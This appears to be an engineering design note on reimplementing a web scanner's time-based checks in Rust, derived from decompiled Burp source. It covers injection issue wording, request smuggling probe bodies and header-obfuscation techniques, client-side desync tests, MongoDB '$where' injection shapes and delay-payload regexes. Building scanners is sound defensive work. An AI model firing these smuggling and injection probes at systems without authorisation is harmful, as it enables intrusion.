| Unidentified code | UNIDENTIFIED_CODE_INJECTION | quote-kind byte (0 double, 1 single, 2 interpolated, 3 unquoted) | 4 High | 2 Firm | `Zbls.Zk` |
| Ruby | RUBY_CODE_INJECTION | quote-kind byte | 4 High | 2 Firm | `Zua5.ZW` |
| Python | PYTHON_CODE_INJECTION | quote-kind byte | 4 High | 2 Firm | `Zhmt.Zt` |
| PHP | PHP_CODE_INJECTION | quote-kind byte | 4 High | 2 Firm | `Zbr5.ZZ` (echo variant `Zbr5.Zf` is 4/3, not timing) |
| Perl | PERL_CODE_INJECTION | quote-kind byte | 4 High | 2 Firm | `Zho3.ZB` |

Evidence object (`Ziug`): request/response of the stored first attack probe, baseline ms (`Zin1.ZK()[0]`), elapsed ms (`Zplm.Zd()`, 0 if timed out). Rendered by `Zwzo` into issue XML fields and by `Zevt.Zr`. [O]

### 4.1 Detail wording (decrypted; HTML is the issue-detail format) [O]

Timing sentence (`Zevt.Zr`, shared by every family; the word in brackets is the family noun):
- elapsed > 0: `The application took <b>{elapsed}</b> milliseconds to respond to the request, compared with <b>{baseline}</b> milliseconds for the original request, indicating that the injected {noun} caused a time delay.`
- elapsed == 0 (timed out): `The application timed out when responding to the request, indicating that the injected {noun} caused a time delay.`
- Nouns by caller: `SQL command` (`Zh6.Zv`), `command` (`Zh1`, OS), `Ruby code`, `Python code`, `PHP code`, `Perl code`, `code` (unidentified), `JavaScript code` (not timing family).

SQL (`Zwv4.Zf`, `Zh6.Zv`): `The {insertion point description} {appears to be | might be} vulnerable to SQL injection attacks. ` ("might be" when the confidence byte is 1; time-based uses 2, so "appears to be"). Then (first payload) `The payload <b>{request payload text}</b> was submitted in the {insertion point}. ` + timing sentence; further evidence is introduced by `<br><br> Additionally, the payload <b>...`. Then the database line chosen by dbcode: `<br><br>The database appears to be Microsoft SQL Server.` / `Oracle.` / `MySQL.` / `PostgreSQL.` / `Microsoft Access.` / `IBM DB2.` / `IBM Informix.`. Then the encoding paragraphs if the flag bits were set by other findings (see 2.4).

OS command (`Zwu8`): `The {ip} appears to be vulnerable to OS command injection attacks. ` + a sentence listing usable metacharacters (`It is possible to use the pipe character (|), the ampersand character (&), the semi-colon character, newline characters, backtick characters (`), the dollar character` or `various shell metacharacters`, selected by the meta-bits) + `. The command output does not appear to be returned in the application's responses, however it is possible to inject time delay commands to verify the existence of the vulnerability.` + payload sentence + timing sentence. When an echo finding was merged in, the wording is ` Additionally it is possible to inject time delay commands to verify the existence of the vulnerability.`.

Code injection (`Zwug`, `Zwu3`, `Zwuj`, `Zwuf`, `Zwvr`): `The {ip} appears to be vulnerable to {Python|Ruby|Perl|PHP} code injection attacks. The submitted value appears to be placed into a dynamically evaluated {Python|Ruby|Perl|PHP} statement, within {an unquoted|a single-quoted|a double-quoted} context.<br><br>The payload <b>{payload}</b> was submitted in the {ip}. ` + timing sentence. PHP uses a placeholder template with `__TIME_DETAILS__`. Unidentified: `The {ip} appears to be vulnerable to code injection attacks. The submitted value appears to be placed into a dynamically evaluated statement, within {quote} context. Burp was unable to confirm precisely which server-side technology is being used, but it appears to be an interpreted language with similarities to Perl or PHP.` followed by the payload and timing sentences. "might be" replaces "appears to be" at confidence 1.

Meta-bits for the OS builder (`Zwaw` arg, 17 = pipe+backtick) [I, from the payload each value is attached to]: 1 pipe, 2 ampersand, 8 newline, 16 backtick, 32 dollar-parenthesis; 4 (semicolon) exists in the wording but no timing payload uses it.

## 5. Request smuggling (`Zg3d`) and client-side desync (`Zhao`)

### 5.1 Request smuggling timing check, "TIMEOUT" detection [O unless tagged]

Purpose: find a front-end/back-end pair that parses Content-Length and Transfer-Encoding differently by sending a request that makes a differing back-end wait for more input (a hang), while a well-formed twin returns at once.

**Permutations** (`Zpmx`): every (technique `Zbbj`, variant `Zwro`) pair with `Zbbj.Zx(Zwro)` true. Variants: CL_TE (code 1, HTTP/1 only), TE_CL (code 2, HTTP/1 only), H2_TE (code 3, HTTP/2 only). Techniques (Transfer-Encoding header treatment): NO_MODIFICATION (all three variants), SINISTER_SPACE (name followed by a space), WICKED_WRAP (header moved to second place with a leading space), LETHAL_LF (a junk header line then a bare LF before the header), GANGSTER_GARETH (name followed by CRLF and a space), KILLER_CHUNKS (an extra Transfer-Encoding header with a random 8-character value after the real one), BOURNE_IDENTITY (value `chunked, identity`) — each HTTP/1 variants only; HTTP2_CRLF_BOOGALOO (H2_TE only: random header name, value containing CRLF then the header). 16 permutations in table order (the `Zpmx` static list), then filtered by the host's HTTP/2 support/config (`applicableTechniquesAndPermutations`). [mutation shapes from the `Zsne` classes; the filter predicate is read from bytecode only: I]

**Probe shapes.** Base probe (`Zqv.Zo`): the original request turned into a POST if it was not one, `Transfer-Encoding: chunked` (mutated by the technique), `Connection: keep-alive`, a random 4-character URL parameter, and the body rewritten as a single chunk containing the original body (wrapped with a random 5-character `name=x` pair on each side when all parameters are URL parameters) followed by the terminal chunk `0\r\n\r\n`; Content-Length recomputed to the whole chunked text. This is the **control** (`Zuox`).

**Attack** (`Zx5i`, built by `Zuox.ZO()` applying `Zwro.ZH()`) is the control with its body edited:
- CL_TE: terminal chunk `0\r\n\r\n` replaced by `1\r\nZ\r\nQ\r\n\r\n`.
- H2_TE: terminal chunk replaced by `1\r\nZ\r\nF\r\n\r\n`.
- TE_CL: `\r\n0\r\n\r\n` replaced by `\r\n0\r\n\r\nX` (one trailing byte after the terminal chunk).
(`Zs65.Zn` is applied after the H2/TE_CL edits, presumably re-deriving the length headers [I].)

**Sequence and thresholds** (`Zg3d.Z_`): eight sequential requests on fresh sends, order attack, control, attack, control, control, attack, control, attack (index table `1,0,1,0,0,1,0,1`). Only the attack requests get an explicit timeout: **9 s** (`Zcsr.Zr = 9 s`, returned by `ZiB()`, no override found). Control requests use the default scan timeout.
- Attack gets any non-empty response (`Zbsg.Zg() != 0`, raw response length): this permutation fails, move to the next permutation (return true).
- Control gets no response (null or empty): the host is unreliable, abort the whole check (return false).
- All eight pass: this is a hit. `Z_` returns false after reporting.
So the confirmation is **four attack/control pairs, in a fixed interleaving, each attack hanging until the 9 s read timeout and each control answering**. There is no delay-length arithmetic.

**Reporting.** `Zg3d.ZQ` builds a `Zsp2` of detection type TIMEOUT with evidence (control, attack). Detection enum `Zpm3` (id, confidence, severity): TIMEOUT (1, tentative 1, medium 3), DESYNC_GUARDIAN (2, 2, 3), REQUEST_TUNNELLING (3, 3, 3), FLIP_STATUS_CODE (4, 2, 4), INTERESTING_REFLECTION (5, 3, 4), TRIGGERS_INTERACTION (6, 3, 4), CL_0 (7, 2, 4). The timing hit alone is **medium / tentative**. If REQUEST_SMUGGLING_INTRUSIVE is enabled, `Zsbm` and `Zsft` run follow-ups that can replace the detection with a higher one; if the severity is still below 4, `Ziux` runs (its strings: `connection: keep-alive`, `content-length`, `Connection`, `close`: the "Connection: close on ambiguous request" guard check, `Zwuz` wording for DESYNC_GUARDIAN). The issue is `REQUEST_SMUGGLING` with variant = technique byte and flag = variant code. For TIMEOUT `Zwuz.Zf` returns null, so there is no extra detail text beyond the issue type's background. [O; follow-up internals I]

Entry guards: `Zw9n.ZI(...)` is checked first and the whole check returns if it is true [I: per-host "already handled" guard]. After the loop, a CL.0 gadget check runs (not timing) when the base method is POST and INTRUSIVE is enabled.

### 5.2 Client-side desync (`Zhao`) [O unless tagged]

Constants: normal wait **2 s** (`Zhao.Zx`), pause-based wait **62 s** (`Zhao.ZS`).

Guards: skip if the host is flagged (`Zh.Za().ZS(host)`, [I: HTTP/2 or already excluded]) or if the original request has a non-empty body, or if `Zw9n.ZI` says done.

Pair test (`ZH` then `ZE`): token = random 16 characters. Request 1 = the original request rewritten as POST with `Content-Length` = length of the original request bytes, `Content-Type: application/x-www-form-urlencoded`, `Connection: keep-alive`, plus the token, sent with timeout = wait. Request 2 = the original request bytes plus the token, sent with the same timeout on the same connection (`Zekt` connection-reuse option [I]). Outcomes (`Zw28`): host skipped; request 1 failed (null or TIMED_OUT) -> `Zi`; request 2 failed; both answered but the request bytes recorded for request 2 differ in length from the original -> discard; both answered -> data. Note a CL-honouring server hangs on request 1 (body never arrives), which is the failure that leads to the pause variant.

Decision (`Zq`):
1. Request 1 failed in the 2 s pass: run the pause-based pass (`ZH(zc58, gadget)`, wait 62 s) instead.
2. Both answered: look up a gadget (`Zw9n.ZV`). If a gadget exists, send a follow-up pair that smuggles the gadget request as the body (2 s pass: `Ze`; 62 s pass: `ZH`). Confidence byte = 2 (firm) when the gadget signature is absent from follow-up response 1 and present in follow-up response 2; otherwise 1 (tentative). With no gadget but both answered: confidence 1.
3. Issue: CLIENT_SIDE_DESYNC, severity 4 (high), confidence 1 or 2, variant byte 1 if the pass used 62 s else 0 (`Zg2f.Zk`, `Zhao.Zh`), evidence = two request/response pairs.

Wording (`Zwuq`, runtime decrypted): `The server {is|may be} vulnerable to client-side desync attacks. ` + one of: "A POST request was sent to the path '{path}' with a second request sent as the body. The server ignored the Content-Length header and did not close the connection, leading to the smuggled request being interpreted as the next request." / "... with a second request inside the body. The server responded before the request body was sent and did not close the connection, which may have lead to the smuggled request being interpreted as the next request. To verify this finding, review the response to 'Request 2' to identify whether it was influenced by the smuggled request." / "... with a delay before sending the request body. The server timed out waiting for the request body but did not close the connection, and when the body was sent it was then interpreted as a new request." (the last is the 62 s pause variant).


#### 5.2.1 Follow-up reading for the port (2026-12-11, #1419)

What the port in `engine/src/scan/timing/client_desync.rs` relies on. Tags: [O] = read in the 51467 decompiled source; [I] = inference.

- **Pair outcomes** (`Zw28`) [O]:
  - `Z_`: the host was flagged meanwhile.
  - `Zw`: request 1 got no response, timed out or threw.
  - `ZH`: request 2 got no response.
  - `Zr`: length mismatch.
  - `ZN(r1, r2)`: both answered.
- **Requests** (`Zhao.ZE`) [O]:
  - Request 1 is the original request through `buildAttackRequestModifier(n)`: method POST, `Content-Length: n`, `Content-Type: application/x-www-form-urlencoded`, `Connection: keep-alive`.
  - Request 2 is the original bytes.
  - Both wait `d` (`Zpi0...Zz(d)`).
  - `Zil7.ZU(token)` on request 1 and `ZP(token)` on request 2 set the same connection token, new for request 1 and reused by request 2 (`Zug_.ZR(token, new)`). [I] This is the one-connection mechanism.
  - The initial pair is skipped as inconclusive (`Zr`) when request 2 did not go out as exactly the declared length (`Zhao.ZH(Zc58, Duration)`). The follow-up pairs have no such check.
- **Pass logic** (`Zhao.Zq`) [O]:
  - `Z_` stops the check.
  - `Zw` asks for the pause pass. `doCheck` runs `Zq` again with 62 s only in that case.
  - For `ZN` or `Zr`, the host's gadget is looked up (`Zw9n.ZV`, cached per host in `Zggr.Z_V`).
  - With a gadget, and unless the gadget already matches response 1 of the initial pair, the follow-up runs:
    - 2 s pass (`followUpClientSideDesync`): request 1 carries the gadget request as its body, with `Content-Length` set to the gadget's length; request 2 is the original.
    - Pause pass (`Zhao.ZH(Zc58, Zg93)`): request 1 declares the gadget's length and sends nothing; request 2 is the gadget request followed by the original.
  - If the follow-up pair is answered, the confidence byte is 2 when the gadget matches response 2 and not response 1, otherwise 1.
  - Otherwise an answered initial pair reports with confidence 1.
- **Gadgets** (`Zf9r`, in this order: CANARY, ROBOTS, FAVICON, SITEMAP) [O]. Each is a keep-alive HTTP/1.1 GET.
  - CANARY (`Zhvj`): `/{t}?{t}={t}` with header `X: {h}`, both 10 random characters. Matches when the response contains `t` and not `h`.
  - ROBOTS (`Zp40`): `/robots.txt`, matches `Allow:`.
  - FAVICON (`Zgt0`): `/favicon.ico`, matches a `content-type` header containing `image/`.
  - SITEMAP (`Zgkz`): `/sitemap.xml`, matches `<url>`, `<sitemap>` or `sitemaps.org`.
  - Matching is case-sensitive (`Zpbf.Zo` gives `Zpbg.ZL(bytes, true)`, so ignore-case is false).
  - [I] The supplier makes a new canary, with new tokens, each time a gadget is taken.
- **Wording** (`Zwuq.Zf`) [O]:
  - Confidence byte 2 gives "is" and byte 1 gives "may be".
  - Variant 0 with byte 2 gives the "sent as the body ... ignored the Content-Length header" text.
  - Variant 0 with byte 1 gives the "responded before the request body was sent ... To verify ..." text.
  - Variant 1 gives the "delay before sending the request body" text.
  - [I] Byte 2 is Firm and byte 1 is Tentative. This matches the wording strength.
- **Severity** [O]: byte 4 (`Zg2f.Zk`), which is high.
- **Wire evidence, Burp 2026.7.1 (51467), 2026-12-11** [O]. A LEGACY_ACTIVE_AUDIT_CHECKS audit of `GET /x?q=1` was run against a logging server that honours Content-Length, over HTTP and over HTTPS (`qa/burp-captures-2026-12-11/client-desync/`). On each:
  - Burp sent `POST /x?q=1` with `Content-Length: 46` (the original request's exact length), `Connection: keep-alive` and no body, with no cache-buster added. So the token is a connection id, not a parameter.
  - It sent the same POST again 2.0 s later. That is the pause pass, after request 1 went unanswered in the 2 s pass.
  - The audit then went quiet for about 62 s.
  - The scanner corpus run shows the same pair for `/scan?a=1&b=two` (`Content-Length: 68`). There, the extension's next audit started 32.8 s later, alongside the pause (#1428).
- **Not ported** [I]:
  - the per-server "already checked" set (`Zw9n.ZI`, keyed on host, `Server:` header, port and request), replaced by once per host;
  - the mid-check flag test `Zh.Za().ZS(host)`;
  - the request-2 option `Zms8.ZC(Zhao.ZK)` of the first pass, whose meaning was not read.

## 6. Proposed Rust design for WebProbe

Existing hooks I checked (no edits made): checks are pure functions over send closures (`engine/src/active_checks.rs`, `scan/checks_sql.rs`: `run_sql_error_check<F: FnMut(&str) -> Option<String>>`), `ScanSpeed {Fast, Normal, Thorough}` (`engine/src/scan/checks_traversal.rs`), `webprobe_variations::Accuracy` (note its `rounds()` 4/6/10 is for response-diff checks, not these 2/3/6), `InsertionPoint { kind, name, value, parent }` and `inject_payload` (`support/src/insertion.rs`, `engine/src/insertion.rs`), and `scan_send::exchange_one_with` (the real sender, stop/budget aware). The doc comment at `engine/src/active_checks.rs:14` and the comments at `scan_checks/graphql.rs:1003,2043` mark where the "not ported" statements are; they should be updated when the port lands.

### 6.1 Module layout

```text
engine/src/scan/timing/
  mod.rs        re-exports; Schedule, Judge, TimedSend, Clock
  schedule.rs   Schedule { control: Entry, attack: Entry, unit: Duration }; const STANDARD, OS_PING
  judge.rs      Probe { elapsed_ms, timed_out }; delayed(), delayed_vs()
  engine.rs     test_payload(), scan_list(), TimingConfig { repeats, baseline_ms, flags }
  payloads.rs   Payload { template, issue, flag, quote, ctx, applies: Applicability }, builders per family+speed
  encode.rs     encode_flags(text, n)  (bit 1 percent-encode, bit 2 NUL prefix)
  families/sql.rs  mysql(), mssql(), postgres(), run_sql_time_based()
  families/os.rs   os_commands(), run_os_time_based()
  families/code.rs python(), ruby(), php(), perl(), unidentified(), confirm_variants(), run_code_injection()
  smuggling.rs  (phase 2) TIMEOUT permutations + 8-probe sequence
  csd.rs        (phase 2) 2 s / 62 s pair test
```

### 6.2 Core types (signatures only)

```rust
/// One probe's measurement. The transport measures; the engine never reads a clock.
pub struct Probe { pub elapsed_ms: u64, pub timed_out: bool, pub response: Option<Vec<u8>> }

pub struct Entry { pub delay_s: u32, pub timeout_offset_s: u32 }
pub struct Schedule { pub control: Entry, pub attack: Entry, pub unit: Duration } // unit = 1 s in production
pub const STANDARD: Schedule = /* control 0/22, attack 20/22 */;
pub const OS_PING: Schedule  = /* control 1/23, attack 21/23 */;

pub trait TimedSend {
    /// Send the already-built request for this payload; return None only if the scan was stopped.
    fn send(&mut self, payload_text: &str, timeout: Duration) -> Option<Probe>;
}
pub trait Clock { fn now(&self) -> Instant; }           // real: Instant::now; tests: ManualClock

pub struct TimingConfig { pub baseline_ms: u64, pub repeats: u8, pub encode_flags: u8, pub ignore_applicability: bool }

pub struct Hit { pub payload: &'static Payload, pub evidence: Probe, pub baseline_ms: u64 }

pub fn test_payload<S: TimedSend>(s: &mut S, p: &Payload, sched: &Schedule, cfg: &TimingConfig) -> Option<Probe>;
pub fn scan_list<S: TimedSend>(s: &mut S, list: &[Payload], ip: &InsertionPoint, sched: &Schedule, cfg: &TimingConfig) -> Option<Hit>;
```

Rules the engine enforces (section 3): substitute every `%%` with `delay_s` (decimal), then `encode_flags`; timeout = `(offset_s * unit) + baseline`, with the 60 s fallback outside [0, 1 h]; `delayed` uses 0.75 of `delay_s * unit` truncated to whole ms and the `delay - 1000 ms` floor (scale the 1000 ms by `unit` in tests; keep 1000 ms in production); `repeats` from accuracy: `Accuracy::MinimizeFalseNegatives => 2, Normal => 3, MinimizeFalsePositives => 6` (add `Accuracy::timing_repeats()`, do not reuse `rounds()`).

### 6.3 Deterministic tests

Three layers, none needing wall-clock waits longer than a few hundred milliseconds:

1. **Pure unit tests with a scripted transport.** `ScriptedSend` implements `TimedSend` by parsing the delay number out of the payload text (the engine already substituted it) and returning `Probe { elapsed_ms: base + delay*1000 + jitter, .. }` from a table. No sleeps. Cases: vulnerable (delay honoured) passes at R=2/3/6 and sends exactly 1+2R requests; first attack not delayed returns after 1 request; control slow (elapsed 21 000 ms) fails; control timed out fails; attack timed out passes without arithmetic; attack at exactly 14 999 ms diff fails and 15 000 ms with elapsed 19 001 passes (boundary of `>= 0.75*delay` and `> delay-1000`); OS schedule boundary 15 750 and 20 001; baseline large (elapsed - baseline rule); timeout value passed to the sender equals 22 s + baseline and 23 s + baseline for OS; timeout fallback when baseline pushes the sum over 1 h.
2. **Injectable unit for loopback tests.** `Schedule.unit` lets a test set 1 delay-second = 10 ms. The loopback server (std `TcpListener`, one thread per connection) reads the request, extracts the delay number with the same regex the family uses (`sleep\((\d+)\)`, `0:0:(\d+)`, `pg_sleep\((\d+)\)`, `ping -[nc] (\d+)`; ping uses N-1), sleeps `n * unit`, answers. `LoopbackSend` implements `TimedSend` with `Clock` + `TcpStream::set_read_timeout`. Because the payload text still carries the real integer (20), only the server and the engine scale it. Assertions: hit found; non-vulnerable server (ignores the number) gives no hit; a server that delays every request by 20 units fails the paired control; a server that never answers the attack hits via timeout; a stop flag mid-list returns None.
3. **Clock.** `Clock` is used only by `LoopbackSend` and by any deadline logic in the smuggling/CSD probes; `ManualClock` lets a test advance time exactly when a scripted exchange "completes", so even transport-level tests do not sleep.

### 6.4 Wiring into existing flow (for the later PR, not done here)

- SQL: after the error/boolean stage, if time-based is enabled in the scan configuration, run MySQL, MSSQL, PostgreSQL lists in that order with the DB flags; `encode_flags` = OR of flags of earlier hits (0 today if none).
- Per-point speed: same rule as the three Burp checks (path folder, `User-Agent`, `Referer` drop to Fast unless Thorough).
- Applicability: integer / date-like from the value (reuse the classification used by existing SQL checks if present, otherwise port `Zrwg` rules in 2.3).
- Issues: reuse the existing SQL injection / OS command injection / code-injection issue types; time-based wording from 4.1; severity High, confidence Firm.
- Sender: `TimedSend` over `exchange_one_with` with a per-request timeout argument (check that it can take 20+ s timeouts and honours the stop flag mid-wait; if not, add a timeout parameter there first).
- Config toggles: TIME_BASED, MYSQL/MSSQL/POSTGRES_SPECIFIC, REQUEST_SMUGGLING_NORMAL/INTRUSIVE as separate switches; default all on, matching Burp.

### 6.5 Port order

1. `timing/{schedule,judge,engine,encode}` + scripted-transport tests (no families).
2. SQL (MySQL, MSSQL, PostgreSQL). Smallest surface, shares the existing insertion/applicability code, and its results feed step 4.
3. OS command (`OS_PING` schedule, merge with the echo issue).
4. Code injection: Ruby, Python lists; PHP, Perl via the all-language list; unidentified + confirm variants + the SQL cross-check (needs step 2 and the SQL-stage result object `{found, encode_flags}`).
5. Request smuggling TIMEOUT (needs a raw HTTP/1 sender with per-request timeout, header-mutation builders, and for H2_TE a raw H2 path; start with the HTTP/1 variants only).
6. Client-side desync (needs connection reuse for two sequential requests on one connection and a 62 s pause budget; last, as it is the only check that needs the pipelined-connection transport).

## 7. Open items

- [I] `Zin1.Zf()` (`Zwj_.Zw`, the "skip applicability" flag): what sets it is not resolved.
- [I] Exact semantics of `Zs31.ZW(bool)`: timing probes pass false, error-stage probes pass true; assumed "follow redirects".
- [I] The `Zppj.Zt` bytecode shows the time-based stage with no guard on earlier findings; confirmed by reading offsets 529-557, but a live test on a build that matches 52685 would settle it.
- [I] Smuggling follow-up classes `Zsbm`, `Zsft`, `Ziux`, `Zw9n` and the CSD gadget matcher `Zg93.ZX` were identified, not fully read.
- [O] Build mismatch (section 0): re-verify constants against 52685 before claiming exactness.
- No Oracle time-based payload exists; do not invent one.

## 7. Server-side JavaScript code injection (`Zg_v`), added 2026-12-11

Ported after the owner lifted the no-timing rule. Sources: payload text read from Burp 2026.7.1's own classes (`Zm5i`, `Zesj`, `Zi8w`, `Zr4w`, `Zu7z` static strings), the selection and timing logic from `Ze6i`, `Zg_v`, `Zrrl`, `Zrwg`, and the Normal-speed payloads checked against the 52685 captures in `qa/burp-captures-2026-12-11/timing-spot-check/` (runs 1 to 4). [O]

- Payloads, in order: `Zm5i` double-quoted, appended, Thorough only; `Zcvj` the value with a `"$where":"..."` member added before every `}` outside a string (`Zu7z`), JSON values only; `Zesj` unquoted, replacing an integer value; `Zi8w` single-quoted, appended, at Normal and up, and at Fast for a non-integer value; `Zr4w` `1);...//`, replacing a JSON value, Normal and up.
- `Zrwg`: a value is JSON only when it is neither an integer nor date-like and `Zxb0.Zh` sniffs JSON.
- `$$` is a new five-character canary (lowercase letters and digits) for every probe; `%%` is the delay in **milliseconds**. No encoding (`Zw9s.Ze(.., 0)`).
- One attack of 20 s against the baseline, then 1, 3 or 6 pairs by accuracy of a 2 s control and a 22 s attack (`Zv`, `Zn`, `Zk`; timeout `ZQ` = 24 s). A lost pair moves on to the next payload.
- Issue (`Zc8d`): High, Firm, evidence = the first attack. Detail `Zwux`: five contexts ("a double-quoted context", "a single-quoted context", "a JSON object in a MongoDB query", "an unquoted context", "a JSON object"), "The name/value pair ... was added to the JSON object in the ..." for the MongoDB case, noun "JavaScript code", and the canary-variable note.
- [I] The 1/3/6 ladder is read from `Zg_v.Zo`'s switch over the accuracy ordinal; the other timing checks use 2/3/6.
